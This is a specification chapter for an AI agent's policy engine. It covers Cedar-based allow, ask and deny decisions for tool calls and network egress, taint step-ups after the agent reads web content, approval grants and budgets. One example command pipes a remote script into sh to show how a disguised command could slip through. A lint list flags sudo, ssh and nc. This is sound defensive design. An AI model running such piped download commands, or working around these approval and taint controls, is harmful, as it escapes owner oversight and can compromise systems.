# 07 — Policy, Approvals and Budgets

`daromadar-policy` decides, for every tool call and every egress connection, whether the action is allowed, needs the
owner's approval, or is denied. It contains the Cedar schema and evaluator, the `policy.toml` compiler and its two
presets, the obligation precedence rules, grants, the taint model, and token/turn/error budgets. The crate is pure
logic: it performs no file, network or database I/O; stores are traits with in-memory implementations here and
PostgreSQL implementations in `daromadar-store-pg` (DDL in spec 13). `GrantStore`, `BudgetStore` and
`PolicyVersionStore` (§9, §11, §12) are the only definitions of those stores: spec 13's `ControlStore` takes them as
supertraits, and `daromadar-store-pg` implements them (spec 00 allows the `daromadar-store-pg → daromadar-policy`
edge for this).

## 1. Scope, crate layout and dependencies

| module | contents |
|---|---|
| `schema` | `SCHEMA_TEXT` (§3), `load_schema()` |
| `action` | `PolicyAction` enum ↔ Cedar action names, tool → action mapping helpers |
| `request` | `PolicyRequest`, `ResourceBinding`, `RunPolicyState`, entity/context construction (§4) |
| `config` | `policy.toml` serde types (§6) |
| `compile` | `policy.toml` → Cedar text, override rewriting, escaping (§6.4) |
| `presets` | `balanced` / `strict` rule lists (§7) |
| `guardrails` | built-in forbids generated from `daromadar_types::netblocks` and `BUILTIN_BLOCKED_HOSTS` (§7.1) |
| `bundle` | `PolicySource` → `CompiledBundle` → `PolicySnapshot` (parse, validate, hash) (§8) |
| `engine` | `PolicyEngine` (`ArcSwap<PolicyState>`), `evaluate`, `reevaluate_for_execution`, `evaluate_connection` (§5, §13, §14) |
| `taint` | taint rules per tool, trusted host set (§10) |
| `grants` | `Grant`, `GrantConstraint`, matching, `grants_for_decision`, `grant_digest`, `GrantStore` + `MemGrantStore` (§11) |
| `budget` | `BudgetConfig`, `BudgetView`, `BudgetStore` + `MemBudgetStore`, usage charging (§12) |
| `approval` | `ApprovalSummary`, expiry, re-evaluation before execution, deny-reason strings for the model (§13) |
| `friction` | policy-friction suggestions from approval statistics (§15) |
| `versions` | `PolicyVersionStore` trait + mem impl, `version_digest`, `reload` orchestration, sealed-vault fallback (§9) |

Normal dependencies: `daromadar-types`, `cedar-policy` (default features only: `ipaddr`, `decimal`, `datetime`
[research: deps Q4-cedar]), `arc-swap`, `serde`, `toml`, `sha2`, `url` (origin parsing for `[trust].origins`,
`[trust].tool_origins` and `--trust`), `thiserror`, `async-trait`. No `tokio`, no `sqlx`, no `hmac` (MACs are computed behind the
`ControlMacKey` trait, §9.5). Versions live only in spec 00. The crate root declares `#![forbid(unsafe_code)]`. All
store traits use `#[async_trait]` (they are used as `Arc<dyn …>`). Shared types used here and owned elsewhere:
`TaintSet` and its bit values (spec 00 §15.1), `daromadar_types::netblocks` (address-class table, content owned by
spec 06 §6.4), `daromadar_types::usage::{Usage, UsageField, UsageSource}` (normalised per-turn usage, spec 00 §15.3;
semantics owned by spec 05 and spec 08 §13.3), and `daromadar_types::control_mac::{ControlMacKey, MacStatus}`
(control-row MACs, §9.5).

Cargo feature `dev-tools` (off by default; spec 00 rule R8 keeps it out of release builds) adds the dev-only Cedar
action `dev_effect` (§3) used by spec 11's M2 acceptance tool `dev_effect_append`. No other feature changes verdicts.

Not used: Cedar partial evaluation and type-aware partial evaluation (`partial-eval`, `tpe` features). Both are
documented as "unstable and subject to breaking changes in any release, including patch releases"
[research: deps Q4-cedar]. Cedar policy templates are not used either (grants are not policies, §11).

## 2. Vocabulary and core types

Canonical names from the design brief §4 are used unchanged.

```rust
/// Cedar action names (exact strings in §3). One per row of the brief's §5 table, plus `egress_connect`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, PartialOrd, Ord, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PolicyAction {
    MemoryRead, MemoryWrite, VaultList,
    HttpGet, HttpMutate,
    BrowserRead, BrowserInteract, BrowserSecretFill,
    WorkspaceExec, WorkspaceRead, WorkspaceWrite,
    ScheduleManage, ScheduleRead,
    Interact, ArtifactRead,
    EgressConnect,
    #[cfg(feature = "dev-tools")]
    DevEffect,                                         // "dev_effect", dev-only (§3)
}
impl PolicyAction {
    pub fn cedar_name(self) -> &'static str;           // "memory_read", …, "egress_connect"
    pub fn from_cedar_name(s: &str) -> Option<Self>;
}

pub enum Verdict { Allow, Ask(Vec<Obligation>), Deny(DenyReason) }

#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, serde::Serialize, serde::Deserialize)]
pub enum ObligationKind { RuleAsk { rule_id: String }, TaintStepUp, SoftBudget }

pub struct Obligation {
    pub kind: ObligationKind,
    /// Text shown on the approval card: the `@ask` value, or a fixed text for TaintStepUp / SoftBudget.
    pub reason: String,
    /// Only for SoftBudget: the threshold (tokens) that was crossed.
    pub soft_threshold: Option<u64>,
}

pub enum DenyReason {
    HardBudget { kind: BudgetKind, used: u64, limit: u64 },
    Forbidden { rule_ids: Vec<String> },   // every satisfied forbid, sorted
    NoPermit,
    EvaluationError { count: usize },      // Cedar reported ≥ 1 evaluation error
    InvalidRequest { detail: String },     // entity/context construction or schema check failed
    PolicyUnavailable,                     // no valid policy is active (§9.3), or the sealed hold is set (§9.5);
                                           // the audit record's detail says `sealed_hold` for the latter
}
pub enum BudgetKind { RunTokens, Turns, ConsecutiveToolErrors, UnknownUsage }

pub struct RuleRef { pub rule_id: String, pub origin: RuleOrigin, pub reason: Option<String>, pub ask: Option<String> }
pub enum RuleOrigin { Guardrail, Preset { name: String }, Toml, CedarFile { path: String } }

/// Result of one evaluation; stored on the ledger row and in the audit payload.
pub struct Evaluation {
    pub verdict: Verdict,
    pub policy_hash: PolicyHash,              // [u8; 32], §8.4
    pub determining: Vec<RuleRef>,            // ALL policies in Cedar's reason set, sorted by rule_id
    pub raised: Vec<Obligation>,              // all obligations before grants
    pub discharged: Vec<(ObligationKind, GrantId)>,
    pub budget: BudgetView,                   // snapshot used for step 1
    pub taint: TaintSet,
    pub destination_trusted: bool,
}
```

The four approval answers of brief §4 are defined in this crate (spec 00 §15 vocabulary homes) and consumed by
`grants_for_decision` (§11.4):

```rust
pub enum Decision {
    AllowOnce,
    AllowForRun,
    AlwaysAllowScoped,
    Deny { feedback: Option<String> },     // ≤ 1,500 chars, scrubbed before storage (§13.6)
}
```

Errors of this crate's store traits (§9, §11, §12). They are this crate's own types; spec 13's `ControlStore` maps its
`StoreError` onto them. Messages never carry row data.

```rust
#[derive(Debug, thiserror::Error)]
pub enum StoreError {
    #[error("control MAC key unavailable (vault sealed)")] KeyUnavailable,          // §9.5
    #[error("grant {grant_id} failed decoding or MAC verification")] Corrupt { grant_id: GrantId },
    #[error("{entity} not found")] NotFound { entity: &'static str },
    #[error("database unavailable")] Unavailable,
    #[error("backend error SQLSTATE {sqlstate}")] Backend { sqlstate: String },
}
#[derive(Debug, thiserror::Error)]
pub enum ConsumeError {
    #[error("grant {0} already consumed")] AlreadyConsumed(GrantId),
    #[error(transparent)] Store(#[from] StoreError),
}
#[derive(Debug, thiserror::Error)]
pub enum ReloadError {
    #[error(transparent)] Load(#[from] PolicyLoadError),
    #[error("vault sealed: unseal to activate a policy")] VaultSealed,                // §9.2, §9.5
    #[error(transparent)] Store(#[from] StoreError),
}
```

## 3. Cedar schema

`SCHEMA_TEXT` is compiled into the binary and parsed once with `Schema::from_cedarschema_str`, which returns
`(Schema, impl Iterator<Item = SchemaWarning>)` [research: deps Q4-cedar]. Any schema warning fails the fast-tier test
S1 (the schema is ours; warnings mean a mistake).

```cedarschema
namespace Daromadar {
  // Context record shared by every action. Optional attributes are present only when the
  // request has the corresponding fact (see §4.3); policies must guard them with `has`.
  type Ctx = {
    trigger_origin: String,          // "interactive" | "scheduled" | "followup" | "api"
    unattended: Bool,                // trigger_origin is "scheduled" or "followup" (no owner present)
    taint: Set<String>,              // subset of "web","browser","http","untrusted_memory","file_from_network"
    tainted: Bool,                   // taint is non-empty
    run_tokens_used: Long,
    run_tokens_reserved: Long,       // open reservations, §12.3
    turn_count: Long,
    consecutive_tool_errors: Long,
    destination_trusted: Bool,       // §10.4 (incl. [trust].origins and workspace_origins for source "workspace"); true when no new destination
    provider: String,                // ProviderId of the current turn; "" when there is none
    tool?: String,                   // MCP tool name; absent for egress_connect
    op?: String,                     // sub-operation, table §4.2
    http_method?: String,            // upper-case
    origin?: String,                 // "https://host[:port]" (IPv6 host bracketed)
    host?: String,                   // normalised host, §4.4
    port?: Long,
    ip?: ipaddr,                     // set at connect time, or when the host is an IP literal
    url_path?: String,               // path only, no query, ≤ 2,048 chars
    source?: String,                 // egress_connect only: "workspace" | "browser" | "daemon_tool" | "provider"
    provider_origin?: Bool,          // egress_connect, source "provider": origin is a configured provider origin
    operator_allowlisted?: Bool,     // present iff ip is present: ip matched an egress.allow_cidrs entry for the scope (spec 06 §6.5)
    binary?: String,                 // workspace_exec: the interpreter, always "sh" in v1 (§4.2)
    path?: String,                   // workspace_*: normalised absolute path inside the container
    vault_handle?: String,           // "vault://ns/key" when the call uses a credential
    pin_match?: Bool                 // present iff vault_handle is present: destination matches a pin
  };

  entity Workspace;
  entity Actor in [Workspace] = { kind: String };                    // "owner" in v1
  entity Run in [Actor, Workspace] = { trigger_origin: String };
  entity Host;
  entity Origin in [Host] = { scheme: String, host: String, port: Long };
  entity Path = { path: String };
  entity Binary = { name: String };
  entity VaultHandle = { namespace: String, key: String, kind: String, pins: Set<String> };
  entity MemoryScope = { quarantine: Bool };
  entity Schedule = { agent_created: Bool };

  action memory_read, memory_write
    appliesTo { principal: [Run], resource: [MemoryScope], context: Ctx };
  action vault_list, interact, artifact_read, schedule_read
    appliesTo { principal: [Run], resource: [Workspace], context: Ctx };
  action http_get, http_mutate, browser_read, browser_interact, egress_connect
    appliesTo { principal: [Run], resource: [Origin], context: Ctx };
  action browser_secret_fill
    appliesTo { principal: [Run], resource: [VaultHandle], context: Ctx };
  action workspace_exec
    appliesTo { principal: [Run], resource: [Binary], context: Ctx };
  action workspace_read, workspace_write
    appliesTo { principal: [Run], resource: [Path], context: Ctx };
  action schedule_manage
    appliesTo { principal: [Run], resource: [Schedule], context: Ctx };
}
```

**Probe:** the cedarschema spelling of the IP extension type (`ipaddr`) and the `entity X = { … }` attribute form are
taken from Cedar's documented grammar but are not covered by the research notes; test S1 parses this exact text, so a
spelling fix found there is a correction, not a design change.

Dev-only action. With feature `dev-tools`, `schema_text()` inserts this line before the namespace's closing brace;
without the feature the action does not exist, so a `policy.toml` rule naming it fails with `UnknownAction` and a
call to it cannot be built:

```cedarschema
  action dev_effect appliesTo { principal: [Run], resource: [Workspace], context: Ctx };
```

`dev_effect` is in neither preset, so it is `Deny(NoPermit)` unless the test configuration adds a rule (spec 11's M2
acceptance uses `actions = ["dev_effect"]`, `effect = "ask"`). It is treated as an Effect action everywhere: it is in
the taint step-up set (§10.3) and its grants use `AnyResource` (§11.3). The policy hash covers the schema text that
was actually compiled (§8.4), so a dev build and a release build never share a hash.

The principal is always the `Run` (with parents `Actor` and `Workspace`), so `principal in Daromadar::Actor::"…"` and
`principal in Daromadar::Workspace::"…"` both work through the hierarchy. Per-run dynamic facts (taint, counters)
are context, never entity attributes, so the entity set for one request is small and rebuilt per request.

## 4. Request and entity construction

### 4.1 Rust request types

```rust
pub struct PolicyRequest {
    pub workspace_id: WorkspaceId,
    pub actor_id: ActorId,             // the run's owning actor
    pub run_id: RunId,
    pub turn_id: Option<TurnId>,
    pub call_id: Option<CallId>,       // None for egress_connect
    pub tool: Option<String>,          // MCP tool name
    pub action: PolicyAction,
    pub binding: ResourceBinding,      // normalised; derived from the binding that call_digest covers
    pub call_digest: Option<[u8; 32]>, // brief §6.1 step 2; None for egress_connect
    pub provider: Option<ProviderId>,
}

pub enum ResourceBinding {
    Memory { scope: String, quarantine: bool, op: MemoryOp },
    Workspace { op: Option<String> },                                  // vault_list, interact, artifact_read, schedule_read
    Web { origin: NormOrigin, method: Option<String>, url_path: Option<String>,
          ip: Option<std::net::IpAddr>, operator_allowlisted: bool,   // ip only for IP-literal URLs
          vault_handle: Option<HandleView>, op: Option<String>, opens_destination: bool },
    SecretFill { handle: HandleView, frame_origin: NormOrigin },
    Exec { interpreter: &'static str },                                // always "sh" in v1 (§4.2)
    File { path: String },
    Schedule { schedule_id: Option<String>, agent_created: bool, op: ScheduleOp },
    Connection { origin: NormOrigin, ip: std::net::IpAddr, source: ConnSource,
                 method: Option<String>, provider_origin: bool, operator_allowlisted: bool },
}
pub struct HandleView { pub handle: String, pub namespace: String, pub key: String, pub kind: String,
                        pub pins: Vec<String>, pub pin_match: bool }
pub enum ConnSource { Workspace, Browser, DaemonTool, Provider }

/// Per-run facts read by the dispatcher from the run row (spec 13 `daromadar.runs`) before each evaluation.
pub struct RunPolicyState {
    pub trigger_origin: TriggerOrigin,
    pub taint: TaintSet,
    pub tainted_at_ms: Option<i64>,        // first moment taint became non-empty
    pub trusted_origins: std::collections::BTreeSet<String>,   // §10.4 classes 1, 2, 4 (class 3/3w come from PolicyConfig)
    pub workspace_origins: std::collections::BTreeSet<String>, // §10.4 class 5: workspace egress only
}
impl RunPolicyState {
    /// Ctx.unattended: no owner is present when the run acts.
    pub fn unattended(&self) -> bool {
        matches!(self.trigger_origin, TriggerOrigin::Scheduled | TriggerOrigin::Followup)
    }
}
```

`pin_match` is computed by trusted daemon code with `Vault::pin_check(workspace scope, handle, target_url)` (spec 04
§10.2; `pin_match = PinCheck.matched`) before the request is built; the policy crate never sees secret values and
never compares a pin with an origin itself. `operator_allowlisted` is computed by the code that knows the address: spec
06's proxy and `HttpClient` for connections (`ConnectRequest.allow_rule.is_some()`), and the dispatcher for
IP-literal tool bindings, using spec 06's `classify` for scope `Sandbox`. The runtime converts spec 16's tool-side
binding (`daromadar_tools::ResourceBinding`, spec 16 §7.3) into this `ResourceBinding`; `call_digest` is computed from
spec 16's binding encoding (`ToolRegistry::call_digest`, brief §6.1 step 2), never from this type.

### 4.2 Per-tool mapping (tool names and classes from the brief §5; schemas in spec 16)

| tool | action | resource entity (uid) | context facts set |
|---|---|---|---|
| `memory_recall`, `memory_timeline` | `memory_read` | `MemoryScope::"<scope>"` | `op` = `recall`/`timeline` |
| `memory_remember`, `memory_forget` | `memory_write` | `MemoryScope::"<scope>"` (`quarantine` = run tainted, spec 15) | `op` = `remember`/`forget` |
| `vault_list_handles` | `vault_list` | `Workspace::"<ws>"` | — |
| `http_request` GET/HEAD | `http_get` | `Origin::"<origin>"` | `http_method`, `origin`, `host`, `port`, `url_path`, `ip` if literal, `vault_handle`+`pin_match` if used |
| `http_request` other methods | `http_mutate` | `Origin::"<origin>"` | same |
| `browser_navigate` | `browser_read` | `Origin::"<target origin>"` | `op`=`navigate`, `origin`, `host`, `port`, `url_path` (opens a destination) |
| `browser_back` | `browser_read` | `Origin::"<back_target origin>"` (spec 06 §14.3 `PlaywrightBridge::back_target`; a call with no known target is refused by spec 16 before evaluation) | `op`=`back`, `origin`, `host`, `port` (opens a destination unless the origin equals the current top origin; the handler withholds the result when the landed origin differs, spec 16 §9.4) |
| `browser_snapshot`, `browser_screenshot`, `browser_wait_for`, `browser_tabs` | `browser_read` | `Origin::"<current tab origin>"` | `op`, `origin`, `host` (opens no destination; `browser_tabs select` opens the selected tab's origin only if it is not yet loaded) |
| `browser_click`, `browser_type`, `browser_select_option`, `browser_press_key` | `browser_interact` | `Origin::"<target frame origin>"` | `op`, `origin`, `host`, `port` |
| `browser_fill_secret` | `browser_secret_fill` | `VaultHandle::"<handle>"` | `origin`/`host`/`port` of the target frame, `vault_handle`, `pin_match` |
| `workspace_exec` | `workspace_exec` | `Binary::"sh"` | `binary` = `"sh"` |
| `workspace_read_file`, `workspace_list_dir`, `workspace_glob`, `workspace_grep` | `workspace_read` | `Path::"<path>"` | `path` = the tool's normalised base `path` argument, `op` = `read_file`/`list_dir`/`glob`/`grep` |
| `workspace_write_file`, `workspace_edit_file` | `workspace_write` | `Path::"<path>"` | `path`, `op` = `write_file`/`edit_file` |
| `schedule_create`, `schedule_cancel` | `schedule_manage` | `Schedule::"<id>"` or `Schedule::"new"` | `op` = `create`/`cancel` |
| `schedule_list` | `schedule_read` | `Workspace::"<ws>"` | — |
| `ask_user`, `notify_user` | `interact` | `Workspace::"<ws>"` | `op` = `ask`/`notify` |
| `artifact_read` | `artifact_read` | `Workspace::"<ws>"` | — |
| (proxy connection) | `egress_connect` | `Origin::"<origin>"` | `source`, `origin`, `host`, `port`, `ip` and `operator_allowlisted` (always), `http_method` for plain-HTTP absolute-form requests, `provider_origin` (§14.1) |
| `dev_effect_append` (feature `dev-tools` only, spec 11) | `dev_effect` | `Workspace::"<ws>"` | — |

Pages that are `about:blank` or have an opaque origin use `Origin::"null"` with `scheme = "about"`, `host = ""`,
`port = 0`.

`Origin::"null"` is never grantable. For a call whose resource or frame origin is `null`, AllowForRun and
AlwaysAllowScoped are NOT offered (AllowOnce, i.e. `CallDigest`, and Deny only). §11.2 rule 7 never matches an
`Origin` or `HandleAtOrigin` constraint whose origin is `null`. `policy.toml [trust].origins` and `--trust` reject
`null` at load and parse. `destination_trusted` is never true by membership for `null` (only by opening no
destination).

**Probe:** P-BROWSER-BACK-1 (live Playwright MCP, pinned version): (1) the `browser_navigate_back` result text
includes the post-navigation page URL, which spec 16's landed-origin check parses; (2) a daemon `browser_evaluate` on
the top document reports `document.activeElement.tagName == 'IFRAME'` with `contentDocument == null` when focus is
inside a cross-origin iframe, so `focused_frame_origin` returns None rather than throwing; (3) a `browser_click` with
an `f<N>e<M>` ref taken before that subframe navigated to another origin fails as a stale ref.

`workspace_exec` takes one `command` string that always runs as `/bin/sh -c <command>` (spec 16 §5.4.18, §9.5). The
binary is therefore always the interpreter: resource `Binary::"sh"`, `context.binary = "sh"`, and grants use
`Binary{name: "sh"}`, which covers every command (§11.3: AlwaysAllowScoped is never offered for `workspace_exec`, and
AllowForRun carries `Warning::InterpreterBinary`). Spec 16's `program` (the first word of the command) is a display
label: it may appear on the approval card and drives the advisory `[lint]` warning (§6.6), and it never enters the
resource, the context or a grant constraint. A label-keyed grant would let `git status; curl … | sh` pass as `git`.
Consequently `binaries` conditions in `policy.toml` and raw Cedar `context.binary` tests are advisory for shell
commands (§6.2).

### 4.3 Construction rules

1. Entities: exactly `Workspace::"<ws>"`, `Actor::"<actor>"` (parent Workspace), `Run::"<run>"` (parents Actor and
   Workspace), and the resource entity (for `Origin`, also its parent `Host::"<host>"`). Built with schema checking
   (`Entities::from_entities(iter, Some(&schema))`) — **Probe:** exact constructor names and the schema-checked
   `Request::new(principal, action, resource, context, Some(&schema))` signature are not in the research notes beyond
   the APIs cited in [research: deps Q4-cedar]; confirm on docs.rs for the pinned version at scaffold.
2. Context: built from `RunPolicyState`, `BudgetView` and the `ResourceBinding`. Absent facts are omitted (never
   empty strings). `u64` counters saturate at `i64::MAX`.
3. Any construction or request-validation error yields `Deny(InvalidRequest)` — never a retry with fewer attributes.
4. Values come only from normalised arguments (§4.4) and daemon state. Free text from the model (HTTP bodies, typed
   text, the `workspace_exec` command and its `program` label) never enters entities or context.
5. `taint` is the set of names of the run's `TaintSet` bits (table §10.1); `unattended` is
   `RunPolicyState::unattended()`.

### 4.4 Normalisation (done before the call digest is computed)

| value | rule |
|---|---|
| host | lower-case; IDNA to ASCII (punycode); strip one trailing dot; IPv6 literals without brackets; IPv4-mapped IPv6 converted to IPv4 |
| origin | `scheme://host[:port]`, scheme `http`/`https` only, default port (80/443) omitted; tijori canonical pins always carry an explicit port (spec 04 §10.1, e.g. `https://api.example.com:443`), so origins are compared with tijori only through `tijori_core::match_origin` / `Vault::pin_check`, never by string equality; an IPv6 host is written in brackets (`https://[2001:db8::1]:8443`, the `url` crate serialisation, as in spec 04 §10.1), while the `host` fact and `Origin.host` attribute stay unbracketed |
| CONNECT target | `host:443` → `https://host`; `host:p` → `https://host:p`; `[v6]:443` → `https://[v6]`; `[v6]:p` → `https://[v6]:p` |
| method | upper-case ASCII token |
| url_path | percent-decoding NOT applied; query and fragment removed; truncated to 2,048 chars |
| path | absolute, `.`/`..` resolved lexically, no trailing `/` except root, must start with the container workspace root (spec 06); otherwise `InvalidRequest` |
| binary | `workspace_exec`: the constant `"sh"` (§4.2) |
| ip | IPv4-mapped IPv6 → IPv4; for a NAT64 address admitted by spec 06's `egress.allow_nat64`, the embedded IPv4 address (the effective destination) |
| vault handle | must match the brief §4 regex, else `InvalidRequest` |

## 5. Evaluation algorithm

### 5.1 Steps (brief §8, normative)

1. **Policy availability.** If the engine state is `Unavailable` → `Deny(PolicyUnavailable)`. If the sealed hold is
   set (§9.5) → `Deny(PolicyUnavailable)` with detail `sealed_hold` (never Allow).
2. **Hard budget.** If any hard limit is reached (§12.2: run tokens used, turns, consecutive tool errors,
   unknown-usage turns) → `Deny(HardBudget)`. Grants are not consulted. Until `m4-policy` (spec 11 §3.4) each
   `soft_run_tokens` threshold `t` is a hard limit here too: `tokens_used + tokens_reserved_open ≥ t` →
   `Deny(HardBudget{RunTokens})`, and step 4 never raises `SoftBudget` (§12.2). The audit integrity hold (resolution B6,
   spec 08 §6.4) is not a step of this algorithm: spec 12 §6.2 step 4c and §7.5 step 0 refuse `Effect` calls during
   the hold before `evaluate` is called (§13.6).
3. **Cedar.** Build entities, request and context (§4.3); `Authorizer::is_authorized(&request, &policy_set,
   &entities)` [research: deps Q4-cedar].
   - If the response diagnostics contain any evaluation error → `Deny(EvaluationError)`. Cedar skips a policy whose
     condition errors [consult: codex Q13], so an errored forbid would otherwise silently stop protecting.
     **Probe:** the accessor is `Diagnostics::errors()`; confirm on docs.rs.
   - If the decision is Deny: if the reason set contains forbids → `Deny(Forbidden{rule_ids})`, else
     `Deny(NoPermit)`. **Probe:** on a Deny caused by a forbid, `Diagnostics::reason()` lists the satisfied forbids;
     test E3 pins the behaviour.
4. **Obligations.** Decision is Allow, so the reason set contains every satisfied permit ("policies that contributed
   to the decision" [research: deps Q4-cedar]). For each: read `@id` and `@ask` with
   `PolicySet::annotation(&policy_id, key)` (do not rely on `@id` replacing the `PolicyId`
   [research: deps Q4-cedar]). Each permit with `@ask` raises `RuleAsk{rule_id}` with the `@ask` text. Then add:
   - `TaintStepUp` if `needs_step_up(action, binding, run, &snapshot.config.trust)` (§10.3);
   - `SoftBudget{threshold}` if a soft threshold is crossed and not yet discharged (§12.2).
   Obligations are deduplicated by `ObligationKind` and sorted.
5. **Grants.** For each obligation, find a grant that matches it (§11.2). A matched grant discharges exactly that one
   obligation. Grants are never consulted for steps 1–3: no grant overrides a Deny.
6. **Verdict.** Remaining obligations non-empty → `Ask(remaining)`; empty → `Allow`.
7. **Record.** Return the full `Evaluation` (determining rules, raised and discharged obligations, policy hash,
   budget snapshot, taint). The dispatcher stores it on the `daromadar.tool_calls` row and as the `evaluation`
   object of the ledger event that records its outcome (spec 08 §4.3); there is no evaluation event of its own (§15).

A plain permit never discharges another permit's `@ask`: if both match, the result is Ask. This is the precedence
xAI documents ("If both kinds of rule match, Ask first wins" [research: priorart A4]) and the one both reviewers
asked for [consult: codex Q13] [consult: agy Q13]. The owner removes an `@ask` for a narrower case with an explicit
`overrides` rule (§6.5), which is visible in the compiled Cedar, or with a grant.

### 5.2 Pseudo-code

```rust
pub enum PolicyState { Active(Arc<PolicySnapshot>), Unavailable { error: String } }
pub struct PolicyEngine {
    state: arc_swap::ArcSwap<PolicyState>,
    schema: Arc<cedar_policy::Schema>,
    authorizer: cedar_policy::Authorizer,
}
impl PolicyEngine {
    /// Parses SCHEMA_TEXT; starts `Unavailable` until `activate` is called. Err only on a build defect.
    pub fn new() -> Result<Self, PolicyLoadError>;
    pub fn activate(&self, snap: PolicySnapshot);
    pub fn mark_unavailable(&self, error: &PolicyLoadError);
    pub fn current(&self) -> Arc<PolicyState>;
    /// Sealed hold (§9.5): set while the vault is sealed and the owner's compiled files differ from the active
    /// built-in snapshot (or from the active snapshot after a sealed `reload`); cleared by a successful reload.
    pub fn sealed_hold(&self) -> bool;
    pub fn set_sealed_hold(&self, on: bool);
}

impl PolicyEngine {
    pub fn evaluate(&self, inp: &EvalInput<'_>) -> Evaluation {
        let state = self.state.load();                                    // Arc<PolicyState>
        let PolicyState::Active(snap) = &**state else { return deny(PolicyUnavailable) };
        if self.sealed_hold() { return deny_detail(PolicyUnavailable, "sealed_hold") }       // §9.5
        if let Some(b) = snap.config.budgets.hard_exceeded(inp.budget) {  // §12.2
            return deny(HardBudget(b));
        }
        let (req, ents) = match build_cedar(&snap.schema, inp) {          // §4.3
            Ok(x) => x, Err(e) => return deny(InvalidRequest(e.safe_detail())),
        };
        let resp = self.authorizer.is_authorized(&req, &snap.policies, &ents);
        let diag = resp.diagnostics();
        if diag.errors().next().is_some() { return deny(EvaluationError { count: diag.errors().count() }) }
        let reason: Vec<PolicyId> = diag.reason().cloned().collect();
        if resp.decision() == cedar_policy::Decision::Deny {
            let forbids = snap.rule_ids_of(&reason, Effect::Forbid);
            return deny(if forbids.is_empty() { NoPermit } else { Forbidden { rule_ids: forbids } });
        }
        let mut raised = BTreeSet::new();
        for pid in &reason {
            if let Some(text) = snap.policies.annotation(pid, "ask") {
                raised.insert(Obligation::rule_ask(snap.rule_id(pid), text));
            }
        }
        if taint::needs_step_up(inp.request.action, &inp.request.binding, inp.run, &snap.config.trust) {
            raised.insert(Obligation::taint_step_up());
        }
        if let Some(t) = snap.config.budgets.soft_crossed(inp.budget) { raised.insert(Obligation::soft(t)); }
        let mut remaining = Vec::new(); let mut discharged = Vec::new();
        for ob in raised.iter() {
            match inp.grants.iter().find(|g| grants::matches(g, ob, inp)) {
                Some(g) => discharged.push((ob.kind.clone(), g.id)),
                None => remaining.push(ob.clone()),
            }
        }
        let verdict = if remaining.is_empty() { Verdict::Allow } else { Verdict::Ask(remaining) };
        Evaluation { verdict, determining: snap.rule_refs(&reason), raised: raised.into_iter().collect(), discharged, .. }
    }
}
```

```rust
pub struct EvalInput<'a> {
    pub request: &'a PolicyRequest,
    pub run: &'a RunPolicyState,
    pub budget: &'a BudgetView,
    pub grants: &'a [Grant],
    pub now_ms: i64,
    /// true only when the input is built by §13.4 (spec 12 §7.5 step 3); the dispatcher's ordinary evaluation
    /// (spec 12 §6.2 step 5), egress evaluation (spec 06 §6.6) and the budget checks pass false.
    pub execution_recheck: bool,
}
```

This is the shape spec 06 §6.6 and spec 12 §6.2 step 5 build. The caller loads candidate grants with
`GrantStore::candidates` (§11.5) just before evaluation. Only `execution_recheck = true` lets a once grant discharge
an obligation (§11.2 rule 5). `EvalInput` has no audit-hold field. `evaluate` is synchronous and deterministic for equal inputs (no clock read: `now_ms` is passed
in).

### 5.3 Truth table

`P` = a plain permit matched; `A`, `B` = `@ask` permits with ids a, b; `T` = taint step-up applies; `S` = soft
threshold crossed; grant columns name the obligations a valid grant covers.

| # | hard budget | Cedar | permits | T | S | valid grants | verdict |
|---|---|---|---|---|---|---|---|
| 1 | exceeded | any | any | any | any | any | Deny(HardBudget) |
| 2 | ok | error in any policy | any | any | any | any | Deny(EvaluationError) |
| 3 | ok | forbid satisfied | any | any | any | any (even all) | Deny(Forbidden) |
| 4 | ok | no permit | — | any | any | any | Deny(NoPermit) |
| 5 | ok | allow | P | no | no | — | Allow |
| 6 | ok | allow | P + A | no | no | none | Ask[RuleAsk a] |
| 7 | ok | allow | P + A | no | no | RuleAsk a | Allow |
| 8 | ok | allow | A + B | no | no | RuleAsk a | Ask[RuleAsk b] |
| 9 | ok | allow | A + B | no | no | RuleAsk a, RuleAsk b | Allow |
| 10 | ok | allow | P | yes | no | none | Ask[TaintStepUp] |
| 11 | ok | allow | P | yes | no | TaintStepUp created before taint | Ask[TaintStepUp] |
| 12 | ok | allow | P | yes | no | TaintStepUp created after taint, taint unchanged since | Allow |
| 13 | ok | allow | A | yes | no | RuleAsk a only | Ask[TaintStepUp] |
| 14 | ok | allow | P | no | yes | none | Ask[SoftBudget] |
| 15 | ok | allow | A | yes | yes | none | Ask[RuleAsk a, TaintStepUp, SoftBudget] |
| 16 | ok | allow | A | no | no | RuleAsk a for another origin / revoked / expired / other run | Ask[RuleAsk a] |
| 17 | ok | allow | A | no | no | AllowOnce grant, digest differs | Ask[RuleAsk a] |
| 18 | ok | allow | P + A, and `A` overridden by rule O (§6.5) | no | no | — | Allow (A not satisfied) |
| 19 | ok | allow | A | no | no | AllowOnce grant, same digest, different `call_id` | Ask[RuleAsk a] |
| 20 | ok | allow | A | no | no | AllowOnce grant for this `call_id`, `execution_recheck = false` | Ask[RuleAsk a] |

## 6. `policy.toml`

### 6.1 Location and top-level keys

`<config dir>/policy.toml` (brief §3 directories). Unknown keys anywhere are a load error (`deny_unknown_fields`).

```toml
version = 1                      # required; only 1 is accepted
preset = "balanced"              # "balanced" (default) | "strict" | "none"
cedar_files = []                 # extra raw Cedar files, relative to <config dir>/policies/ (§8.1)

[preset_options]
disable = []                     # preset rule ids to drop entirely (never guardrails)

[trust]
# [trust].origins: exact origins trusted for WORKSPACE-container egress only (egress_connect, source = workspace; §10.4 class 3w). Never trusted for http_get / browser_read / browser_navigate.
origins = [                      # default when the key is omitted: the package registries below; editable, [] = none
  "https://pypi.org", "https://files.pythonhosted.org", "https://registry.npmjs.org",
  "https://crates.io", "https://static.crates.io", "https://index.crates.io",
  "https://github.com", "https://codeload.github.com", "https://objects.githubusercontent.com",
  "https://proxy.golang.org", "https://sum.golang.org",
]
tool_origins = []  # exact origins added to every run's trusted host set for tool-level destinations (§10.4 class 3); default empty. Do not list origins whose content third parties control (code forges, package registries).

[guardrails]
blocked_domains = []             # added to the built-in blocked hosts (§7.1); patterns as in §6.3
                                 # (blocked address ranges are NOT set here: daromadar.toml egress.extra_blocked_cidrs, §7.1)

[lint]
flag_binaries = ["sudo", "su", "mount", "ssh", "scp", "docker", "podman", "nc"]   # advisory only (§6.6)

[budgets]                        # §12.1
